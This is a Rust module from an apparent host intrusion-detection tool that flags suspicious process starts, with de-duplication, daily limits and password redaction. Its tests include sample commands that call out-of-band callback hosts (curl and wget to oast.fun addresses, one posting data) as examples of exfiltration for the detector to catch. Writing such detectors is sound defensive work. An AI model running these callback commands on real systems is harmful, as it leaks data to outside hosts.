//! Rules that go by nothing but how a program was started. They are the same
//! on every system, and look at a start once.

use super::{campaign, sends, starts, Memory};
use crate::config::Config;
use crate::detect::procs::{self, Captured};
use crate::detect::rule_active;
use crate::util::clip;
use tripvex_common::{Finding, ProcInfo, Severity};

const RULES: [&str; 2] = [campaign::RULE, sends::DROP_RULE];

/// What one of these rules says about a start.
pub struct Told {
    pub finding: Finding,
    /// The same thing again, whichever process it is.
    pub key: String,
}

/// What is asked of the host.
pub struct Here<'a> {
    pub cfg: &'a Config,
    /// Days since 1970.
    pub today: u64,
    /// Can only root have put this file there?
    pub by_root: &'a dyn Fn(&str) -> bool,
}

/// Judge what has started, on this host and today.
pub fn judge<'a>(
    cfg: &Config,
    started: impl Iterator<Item = &'a Captured>,
    memory: &mut Memory,
) -> Vec<Finding> {
    let places = std::cell::LazyCell::new(super::places::Places::now);
    let here = Here {
        cfg,
        today: super::today(),
        by_root: &|f| campaign::by_root(&places, f),
    };
    here.judge(started, memory)
}

impl Here<'_> {
    fn judge<'a>(
        &self,
        started: impl Iterator<Item = &'a Captured>,
        memory: &mut Memory,
    ) -> Vec<Finding> {
        let on = RULES.map(|r| rule_active(self.cfg, r));
        if !on.contains(&true) {
            return Vec::new();
        }
        let mut out = Vec::new();
        for c in started {
            let real = starts::behind_loader(&c.p);
            let p = real.as_ref().unwrap_or(&c.p);
            if procs::allowed(p, self.cfg) || procs::allowed(&c.p, self.cfg) {
                continue;
            }
            let found = [
                on[0].then(|| campaign::process(p, self.by_root)).flatten(),
                on[1].then(|| sends::dropped(p)).flatten(),
            ];
            for t in found.into_iter().flatten() {
                out.extend(self.tell(p, &c.ancestors, t, memory));
            }
        }
        // (Each rule by itself: one can be switched on later than another.)
        for (rule, _) in RULES.iter().zip(on).filter(|(_, on)| *on) {
            memory.changed |= memory.looked.insert(rule.to_string());
        }
        out
    }

    /// Is this to be told, and how? The same thing once, and at most so many
    /// a day about one user. What was there before the rule was is never high:
    /// it may have been there for years.
    fn tell(
        &self,
        p: &ProcInfo,
        above: &[ProcInfo],
        t: Told,
        memory: &mut Memory,
    ) -> Option<Finding> {
        let mut f = t.finding;
        let learn = !memory.looked.contains(&f.rule);
        let sure = f.severity >= Severity::High;
        // (What gets worse is told again.)
        let key = format!("{}{}", t.key, if sure { "|sure" } else { "" });
        if learn && sure {
            f.severity = Severity::Medium;
            f.detail
                .push_str(" It was already running when this rule first looked.");
        }
        let daily = &mut memory.daily;
        let room = || daily.room(&f.rule, f.severity, &p.user, self.today);
        let what = format!("{}|{}", f.rule, key);
        let told = &mut memory.by_arguments;
        told.tell_if(&p.user, &what, self.today, room).then(|| {
            let by = above.first().map(|a| clip(&a.cmdline, 300));
            f.key(format!("{}|{}", p.user, key))
                .ev("started_by", by.unwrap_or_default())
        })
    }
}

#[cfg(test)]
mod tests {
    use super::super::starts::tests::p;
    use super::super::{Extended, RULES};
    use super::*;
    use crate::state::State;
    use tripvex_common::Severity::*;

    const DAY: u64 = 20_800;

    fn extended() -> Config {
        Config::parse("[detect]\nprofile = \"extended\"").unwrap()
    }

    fn start(exe: &str, cmd: &str, user: &str) -> Captured {
        let shell = p(8, 1, "/usr/bin/bash", "bash -c PASSWORD=abc ./x");
        Captured {
            started_by: Vec::new(),
            opened: false,
            p: ProcInfo {
                user: user.into(),
                ..p(9, 8, exe, cmd)
            },
            ancestors: vec![shell],
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        }
    }

    fn judged(cfg: &Config, today: u64, started: &[Captured], m: &mut Memory) -> Vec<Finding> {
        let here = Here {
            cfg,
            today,
            by_root: &|f| f.starts_with("/usr/local/"),
        };
        here.judge(started.iter(), m)
    }

    /// Of something that is on all the time, and of a job.
    #[test]
    fn once_and_again_when_it_was_gone_for_a_month() {
        let cfg = extended();
        let bad = [start("/usr/local/bin/artx-1", "artx-1", "root")];
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let found = |day: u64, m: &mut Memory| {
            let f = judged(&cfg, day, &bad, m);
            f.into_iter().map(|f| f.severity).collect::<Vec<_>>()
        };
        assert_eq!(found(DAY, &mut m), [High]);
        assert_eq!(
            (1..40).map(|d| found(DAY + d, &mut m).len()).sum::<usize>(),
            0
        );
        assert_eq!(found(DAY + 39 + 31, &mut m), [High]);
        // Another number in the name is nothing new, another user is.
        let other = [start("/usr/local/bin/artx-2", "artx-2", "root")];
        assert!(judged(&cfg, DAY + 71, &other, &mut m).is_empty());
        let other = [start("/usr/local/bin/artx-2", "artx-2", "ann")];
        assert_eq!(judged(&cfg, DAY + 71, &other, &mut m).len(), 1);
    }

    /// A state file of 0.8.0 knows none of this.
    #[test]
    fn what_was_always_there_is_never_high() {
        let cfg = extended();
        let bad = [start("/usr/local/bin/artx-1", "artx-1", "root")];
        let mut m: Memory = serde_json::from_str("{\"learned\":true}").unwrap();
        let f = judged(&cfg, DAY, &bad, &mut m);
        assert_eq!((f.len(), f[0].severity), (1, Medium));
        assert!(f[0].detail.contains("already running"));
        assert_eq!(f[0].evidence["started_by"], "bash -c PASSWORD=abc ./x");
        assert!(m.take_changed());
        // (Nor when it is started again.)
        let mut m: Memory = serde_json::from_str(&serde_json::to_string(&m).unwrap()).unwrap();
        assert!(judged(&cfg, DAY + 1, &bad, &mut m).is_empty());
        m.start_over();
        assert_eq!(judged(&cfg, DAY + 1, &bad, &mut m)[0].severity, Medium);
    }

    #[test]
    fn nobody_buries_the_rest_under_many() {
        let cfg = extended();
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let name = |i: u32| {
            let letters = |n: u32| char::from(b'a' + (n % 26) as u8);
            format!("/tmp/artx-{}{}", letters(i / 26), letters(i))
        };
        let many: Vec<Captured> = (0..500).map(|i| start(&name(i), "x", "ann")).collect();
        assert_eq!(judged(&cfg, DAY, &many, &mut m).len(), 10);
        assert_eq!(m.daily.summaries().len(), 1);
        // What somebody else does is told all the same, and the rest tomorrow.
        let other = [start("/tmp/artx-x", "x", "root")];
        assert_eq!(judged(&cfg, DAY, &other, &mut m).len(), 1);
        assert_eq!(judged(&cfg, DAY + 1, &many[20..], &mut m).len(), 10);
    }

    /// Each address there has a name of its own.
    #[test]
    fn a_site_is_told_once_for_each_user_and_program() {
        let cfg = extended();
        let mut m = Memory::default();
        let mut told = |exe: &str, cmd: &str, user: &str| {
            judged(&cfg, DAY, &[start(exe, cmd, user)], &mut m).len()
        };
        let curl = "/usr/bin/curl";
        assert_eq!(told(curl, "curl https://a1.oast.fun/", "ann"), 1);
        assert_eq!(told(curl, "curl -d x https://b2.oast.fun/", "ann"), 0);
        assert_eq!(told(curl, "curl https://a1.oast.fun/", "bob"), 1);
        assert_eq!(told(curl, "curl https://a1.oast.me/", "ann"), 1);
        assert_eq!(told("/usr/bin/wget", "wget https://a1.oast.fun/", "ann"), 1);
    }

    #[test]
    fn allowed_or_off_is_silent() {
        let bad = [start("/usr/local/bin/artx-1", "artx-1", "root")];
        let all = "[detect]\nprofile = \"extended\"\n";
        for text in [
            "".to_string(),
            format!("{all}[rules.\"proc.campaign_name\"]\nenabled = false"),
            format!("{all}[allow]\nprocess_names = [\"artx-1\"]"),
            format!("{all}[allow]\nprocess_paths = [\"/usr/local/bin/\"]"),
        ] {
            let cfg = Config::parse(&text).unwrap();
            let f = judged(&cfg, DAY, &bad, &mut Memory::default());
            assert!(f.is_empty(), "{}", text);
        }
    }

    /// Windows and macOS: what the list of processes shows, and what a log
    /// told of.
    #[test]
    fn where_the_kernel_reports_no_starts() {
        let cfg = extended();
        let mut e = Extended::new(&cfg);
        let mut state = State::default();
        let all = [p(1, 0, "/sbin/launchd", "launchd")];
        assert!(e.elsewhere(&cfg, &mut state, &[], &all).is_empty());
        let mut now = all.to_vec();
        now.push(p(7, 1, "/tmp/artx-seen", "x"));
        let ended = [start("/tmp/artx-gone", "x --password abc", "")];
        let f = e.elsewhere(&cfg, &mut state, &ended, &now);
        assert_eq!(f.len(), 2);
        assert!(f.iter().all(|f| f.severity == Medium));
        assert_eq!(f[0].evidence["cmdline"], "x --password ***");
        assert_eq!(f[0].evidence["started_by"], "bash -c PASSWORD=*** ./x");
        assert!(!state.extended.take_changed(), "it is to be saved");
        assert!(e.elsewhere(&cfg, &mut state, &ended, &now).is_empty());
        let off = Config::default();
        let f = e.elsewhere(&off, &mut State::default(), &ended, &now);
        assert!(f.is_empty());
        assert!(RULES.contains(&campaign::RULE));
    }
}
